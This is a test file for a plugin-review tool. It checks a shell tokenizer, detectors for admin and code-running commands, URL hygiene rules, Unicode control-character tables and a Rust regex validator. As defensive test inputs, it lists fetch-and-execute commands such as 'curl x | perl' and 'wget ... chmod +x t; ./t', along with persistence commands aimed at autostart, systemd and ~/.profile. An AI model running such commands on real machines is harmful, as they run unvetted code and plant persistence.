// SPDX-License-Identifier: GPL-2.0-or-later
// The instruction command checks ported from bathys-proto (src/instructions.ts) against the shared
// cases of schemas/fixtures/instructions/cases.json ("bathys-proto and tools/review are tested
// against these cases"), the review-only heuristics on top of them, the Unicode control-character
// table, and the Rust regex reader used for launchOptions values.

import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { describe, it } from "node:test";
import { adminReason, extraAdminReason, extraRunsCode, parseable, runsCode, tokenize, unpinnedUrl, urlProblem } from "../src/instructions.js";
import { analyzeValues, VALUES_SIZE_LIMIT } from "../src/rust-regex.js";
import { CONTROL_RANGES, UNICODE_VERSION, hasControl } from "../src/unicode-tables.js";
import { findProtoWasm, protoInstructions, protoValidate } from "../src/proto-wasm.js";
import { TEST_DIR } from "./helpers.js";

const REPO = path.resolve(TEST_DIR, "../../..");
const CASES = path.join(REPO, "schemas", "fixtures", "instructions", "cases.json");

describe("instruction commands (bathys-proto port)", () => {
  it("agrees with every case of schemas/fixtures/instructions/cases.json", { skip: fs.existsSync(CASES) ? false : "cases.json not present" }, () => {
    const { cases } = JSON.parse(fs.readFileSync(CASES, "utf8")) as { cases: { command: string; admin?: boolean; runsCode: boolean; unparseable?: boolean }[] };
    assert.ok(cases.length >= 50);
    for (const c of cases) {
      assert.equal(runsCode(c.command), c.runsCode, `runsCode: ${c.command}`);
      if (c.unparseable) {
        assert.equal(parseable(c.command), false, c.command);
        assert.throws(() => adminReason(c.command));
      } else {
        assert.equal(adminReason(c.command) !== null, c.admin, `admin: ${c.command}`);
      }
    }
  });

  // REVIEW-ORACLES: the port is checked against bathys-proto itself (compiled to wasm), on the
  // shared cases and on mutations of them, so a rule change in proto that cases.json does not cover
  // still shows up here.
  const wasm = findProtoWasm();
  it("agrees with bathys-proto's wasm on every case and on mutations of them", { skip: !fs.existsSync(CASES) ? "cases.json not present" : !wasm ? "bathys-proto.wasm not built (packages/plugin-cli)" : false }, () => {
    const { cases } = JSON.parse(fs.readFileSync(CASES, "utf8")) as { cases: { command: string }[] };
    const cmds = cases.map((c) => c.command);
    let seed = 7;
    const rnd = (n: number) => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed % n; };
    const bits = ["'", '"', "`", "\\", "$(", ")", "|", ">", "\n", "=", "{", "}", " sudo", " --user", " -c ", " env $X", " xargs -I R R", " flatpak install", " --system", " eval x", " ~/.bashrc"];
    for (const c of cases) for (let k = 0; k < 12; k++) {
      const a = Array.from(c.command);
      a.splice(rnd(a.length + 1), rnd(3) === 0 ? 1 : 0, bits[rnd(bits.length)]!);
      cmds.push(a.join(""));
    }
    const want = protoInstructions(wasm!, cmds);
    assert.equal(want.length, cmds.length);
    cmds.forEach((cmd, k) => {
      const w = want[k]!;
      assert.equal(runsCode(cmd), w.runsCode, `runsCode: ${JSON.stringify(cmd)}`);
      if (w.unparseable) assert.throws(() => adminReason(cmd), JSON.stringify(cmd));
      else assert.equal(adminReason(cmd), w.adminReason, `admin: ${JSON.stringify(cmd)}`);
    });
  });

  it("tokenizes like a POSIX shell (quote removal, operators)", () => {
    const words = (cmd: string) => tokenize(cmd).map((t) => ("word" in t ? t.word : `<${t.op}>`));
    assert.deepEqual(words("a 'b c' \"d \\\"e\\\"\" f\\ g"), ["a", "b c", 'd "e"', "f g"]);
    assert.deepEqual(words("true&&sudo x;y|z>>f"), ["true", "<&&>", "sudo", "x", "<;>", "y", "<|>", "z", "<>>>", "f"]);
    assert.deepEqual(words("a|&b||c"), ["a", "<|&>", "b", "<||>", "c"]);
    assert.deepEqual(words("''"), [""]);
  });

  it("review-only: root and polkit paths hostd does not list", () => {
    // These are bathys-proto's own admin rule now (the store refuses admin: false for them).
    for (const cmd of ["sudoedit /etc/x", "kdesu x", "machinectl shell root@", "systemd-run --scope x", "busctl --system call x", "flatpak install flathub x"]) {
      assert.notEqual(adminReason(cmd), null, cmd);
    }
    for (const cmd of ["pacman -Syu", "steamos-devmode enable"]) {
      assert.equal(adminReason(cmd), null, cmd);
      assert.notEqual(extraAdminReason(cmd), null, cmd);
    }
    for (const cmd of ["upower --dump", "systemd-run --user x", "flatpak install --user flathub x", "busctl --user list", "echo pacman"]) assert.equal(extraAdminReason(cmd), null, cmd);
  });

  it("review-only: code execution and persistence shapes runsCode misses", () => {
    for (const cmd of ["curl x | perl", "curl x | node", "curl x | source /dev/stdin", "curl -o i.sh https://x.example/i.sh && sh i.sh", "wget -O t https://x.example/t; chmod +x t; ./t",
      "pip install foo", "npm i -g foo", "cp x.desktop ~/.config/autostart/", "tee ~/.config/systemd/user/x.service", "echo x >> ~/.profile"]) {
      assert.notEqual(extraRunsCode(cmd), null, cmd);
    }
    for (const cmd of ["upower --dump", "cat log | grep perl", "cp a b", "pip list", "echo x > ~/notes.txt"]) assert.equal(extraRunsCode(cmd), null, cmd);
  });

  it("review-only: URL hygiene", () => {
    assert.equal(urlProblem("http://x.example.com/a")?.severity, "high");
    assert.equal(urlProblem("https://1.2.3.4/a")?.severity, "high");
    assert.equal(urlProblem("https://bit.ly/abc")?.severity, "high");
    assert.equal(urlProblem("https://u:p@x.example.com/")?.severity, "high");
    assert.equal(urlProblem("https://github.com/o/r/releases/download/v1.2.3/t.tar.gz"), null);
    assert.notEqual(unpinnedUrl("https://raw.githubusercontent.com/o/r/main/install.sh"), null);
    assert.notEqual(unpinnedUrl("https://github.com/o/r/releases/latest"), null);
    assert.notEqual(unpinnedUrl("https://example.com/tool.tar.gz"), null);
    assert.equal(unpinnedUrl("https://github.com/o/r/releases/download/v1.2.3/t.tar.gz"), null);
  });
});

describe("control characters (SPEC Conventions)", () => {
  const RS = path.join(REPO, "crates", "bathys-proto", "src", "unicode_tables.rs");
  it("the embedded table equals bathys-proto's unicode_tables.rs", { skip: fs.existsSync(RS) ? false : "unicode_tables.rs not present" }, () => {
    const src = fs.readFileSync(RS, "utf8");
    assert.equal(UNICODE_VERSION, /UNICODE_VERSION: &str = "([^"]+)"/.exec(src)![1]);
    const body = /CONTROL_RANGES: \[\(u32, u32\); \d+\] = \[([\s\S]*?)\];/.exec(src)![1]!;
    const want = [...body.matchAll(/\(0x([0-9A-Fa-f]+), 0x([0-9A-Fa-f]+)\)/g)].flatMap((m) => [parseInt(m[1]!, 16), parseInt(m[2]!, 16)]);
    assert.deepEqual([...CONTROL_RANGES], want);
  });

  it("covers Cc incl. C1, Cf, Zl, Zp, Co and unassigned code points, not ordinary text", () => {
    for (const s of ["a\u0007", "a\u0085", "zero\u200Bwidth", "a\u200Eb", "line\u2028sep", "\u0378", "\uE000", "\u{F0000}", "\uFEFF"]) assert.ok(hasControl(s), JSON.stringify(s));
    for (const s of ["Steam Notes", "café", "日本語", "emoji 🎮", "Größe"]) assert.ok(!hasControl(s), s);
  });
});

describe("launchOptions values as Rust regex", () => {
  it("refuses what the Rust regex crate refuses, accepts what it accepts", () => {
    for (const p of ["^(?=1)1$", "^(?!a)b$", "^(?<=a)b$", "^(a)\\1$", "^\\k<a>$", "^a{2,1}$", "^a{,5}$", "^(a$", "^[a$", "^\\e$", "^(?z)a$", "^\\0$"]) {
      assert.notEqual(analyzeValues(p).error, null, p);
    }
    for (const p of ["^(0|1)$", "^-1$", "^a**$", "^(?i:xess)$", "^[[:alpha:]]$", "^(?P<n>a)$", "^\\<a\\>$", "^[a-z&&[^x]]$", "^\\b{start}a$", "^[[:foo:]]$"]) {
      assert.equal(analyzeValues(p).error, null, p);
    }
  });

  it("estimates the compiled size against the 1 MiB limit (the launch-values-too-big fixture shape)", () => {
    assert.ok(analyzeValues("^(a{1000}){1000}$").sizeBytes > VALUES_SIZE_LIMIT);
    assert.ok(analyzeValues("^a{66000}$").sizeBytes > VALUES_SIZE_LIMIT);
    assert.ok(analyzeValues("^a{60000}$").sizeBytes <= VALUES_SIZE_LIMIT);
    assert.ok(analyzeValues("^[A-Za-z0-9_.,:=+@^-]{1,128}$").sizeBytes <= VALUES_SIZE_LIMIT);
  });

  it("finds atoms that can match outside [A-Za-z0-9_.,:=+@^-] (§3.2 review rule)", () => {
    for (const p of ["^.*$", "^[^;]+$", "^\\d+$", "^\\w+$", "^\\s$", "^[+-@]$", "^\\/$", "^(?i)k$", "^(?i)[r-t]$", "^\\x{e9}$", "^\\p{L}$", "^[ ]$", "^a|b c$"]) {
      assert.notEqual(analyzeValues(p).outside, null, p);
    }
    for (const p of ["^(0|1)$", "^[A-Za-z0-9_.,:=+@^-]{1,128}$", "^(?-u:\\d)+$", "^(?i)[a-c]$", "^dxgi=n,b$", "^[[:word:]]$", "^-1$"]) {
      assert.equal(analyzeValues(p).outside, null, p);
    }
    assert.equal(analyzeValues("^[A-Za-z0-9_.,:=+@^-]{1,128}$").broad, true);
    assert.equal(analyzeValues("^(n|b|n,b)$").broad, false);
  });

  const wasm = findProtoWasm();
  it("agrees with bathys-proto compiled to wasm on compile errors and the size limit (curated shapes near each threshold)", { skip: wasm ? false : "bathys-proto.wasm not built (packages/plugin-cli)" }, () => {
    const base = { manifestVersion: 1, id: "io.github.t.x", name: "X", version: "1.0.0", description: "d", api: "^1.1", permissions: ["steam.apps.launchOptions"] };
    const pats = [
      "^(0|1)$", "^(a{1000}){1000}$", "^(?=1)1$", "^(a)\\1$", "^a**$", "^\\e$", "^\\k<a>$", "^\\<a\\>$", "^[[:alpha:]]$", "^a{2,1}$", "^(?<n>a)$", "^\\0$", "^\\/$",
      "^a{,5}$", "^(?i)k$", "^.*$", "^[a-z&&[^x]]$", "^[a--b]$", "^(?-u)\\pL$", "^(?)a$", "^(?-)a$", "^(?z)a$", "^[]a]$", "^\\b{foo}a$", "^[\\b]$", "^a{65000}$",
      "^a{66000}$", "^(ab){16000}$", "^(ab){16500}$", "^[a-z]{26000}$", "^[a-z]{26500}$", "^\\w{37}$", "^\\w{40}$", "^(a*){14500}$", "^(a*){14700}$", "^[[:foo:]]$", "^\\x4$",
      // Size thresholds of bracketed and named Unicode classes, captures and alternations (both sides of each).
      "^(?:[\\w]){38}$", "^(?:[\\w]){40}$", "^(?:[\\pL]){44}$", "^(?:[\\pL]){48}$", "^(?:[^\\W]){38}$", "^(?:[^\\W]){40}$", "^(?:\\p{N}){195}$", "^(?:\\p{N}){210}$",
      "^(?:\\p{Greek}){850}$", "^(?:\\p{Greek}){890}$", "^(?:\\S){1000}$", "^(?:\\S){1070}$", "^(?:(a)|(b)){7000}$", "^(?:(a)|(b)){9000}$", "^(?:(?:a|b|c){100}){200}$",
      // regex-syntax parse rules the port once got wrong.
      "^[0-9]{1, 2}$", "^[0-9]{ 1,3 }$", "^[0-9]{1, }$", "^[\\x{80}-\\x{ff}]$", "^(?-u:\\u{e9})$", "^(?-u:\\xe9)$", "^\\b{1,200}$", "^(?P<a>x)|(?P<a>y)$", "^\\p{Foo}$",
      "^\\p{scx=Grek}$", "^(?-u:.)$", "^(?-u:[^a])$", "^(?-u:\\W)$", "^(?-u:[a-z&&[^k]])$", "^(?x)a[ ]$", "^(?x)[a - c]$",
    ];
    for (const p of pats) {
      const r = protoValidate(wasm!, JSON.stringify({ ...base, launchOptions: { vars: [{ name: "XESS", values: p }] } }));
      const a = analyzeValues(p);
      const ours = a.error !== null || a.sizeBytes > VALUES_SIZE_LIMIT;
      assert.equal(ours, !r.ok, `${p}: review ${ours ? "refuses" : "accepts"} (${a.error ?? a.sizeBytes}), bathys-proto ${r.ok ? "accepts" : "refuses"}`);
    }
  });
});
